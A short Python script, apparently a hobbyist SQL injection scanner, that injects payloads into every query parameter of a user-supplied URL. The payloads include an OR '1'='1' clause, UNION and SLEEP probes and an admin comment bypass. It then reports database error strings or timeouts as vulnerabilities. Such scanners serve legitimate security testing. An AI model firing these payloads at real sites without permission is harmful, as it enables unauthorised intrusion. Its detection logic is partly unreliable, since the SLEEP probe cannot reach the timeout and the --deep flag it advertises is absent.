#!/usr/bin/env python3
"""
SQL Injection Detector - Fahril Security Tools
Author: Fahril
Usage: python sqli_detector.py <target_url>
Example: python sqli_detector.py http://testphp.vulnweb.com/artists.php?artist=1
"""

import requests
import sys
import time
from urllib.parse import urlparse, parse_qs, urlencode

banner = """
╔═══════════════════════════════════════╗
║   SQL Injection Detector v1.0         ║
║   Author: Fahril                      ║
║   [Educational Purpose Only]          ║
╚═══════════════════════════════════════╝
"""

class SQLiDetector:
    def __init__(self, url):
        self.url = url
        self.payloads = [
            "'",
            "\"",
            "' OR '1'='1",
            "1' ORDER BY 1--",
            "1' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "admin' --",
        ]
        self.vulnerable = False
        
    def test_payload(self, payload):
        """Test single payload on target URL"""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        for param in params:
            original_value = params[param][0]
            params[param][0] = original_value + payload
            
            new_query = urlencode(params, doseq=True)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
            
            try:
                print(f"[*] Testing: {payload[:30]}...")
                response = requests.get(test_url, timeout=10)
                
                # Detect SQL errors
                sql_errors = [
                    "mysql", "sql syntax", "ora-", "postgresql",
                    "microsoft ole db", "unclosed quotation mark",
                    "sqlite", "you have an error"
                ]
                
                for error in sql_errors:
                    if error in response.text.lower():
                        print(f"[!] VULNERABLE! {error.upper()} detected!")
                        print(f"[!] Parameter: {param}")
                        print(f"[!] Payload: {payload}")
                        return True
                        
            except requests.exceptions.Timeout:
                print(f"[!] Timeout detected - possible Blind SQLi")
                return True
            except Exception as e:
                print(f"[-] Error: {e}")
                
        return False
    
    def scan(self):
        """Main scanning function"""
        print(banner)
        print(f"[*] Target: {self.url}")
        print(f"[*] Testing {len(self.payloads)} payloads...\n")
        
        for payload in self.payloads:
            if self.test_payload(payload):
                self.vulnerable = True
                print(f"\n[+] SQL Injection CONFIRMED!\n")
                return
            time.sleep(0.5)  # Rate limiting
            
        if not self.vulnerable:
            print("\n[-] No SQL Injection detected")
            print("[*] Try advanced scanning with --deep flag")

def main():
    if len(sys.argv) < 2:
        print("Usage: python sqli_detector.py <url>")
        print("Example: python sqli_detector.py 'http://target.com/page?id=1'")
        sys.exit(1)
    
    target = sys.argv[1]
    scanner = SQLiDetector(target)
    scanner.scan()

if __name__ == "__main__":
    main()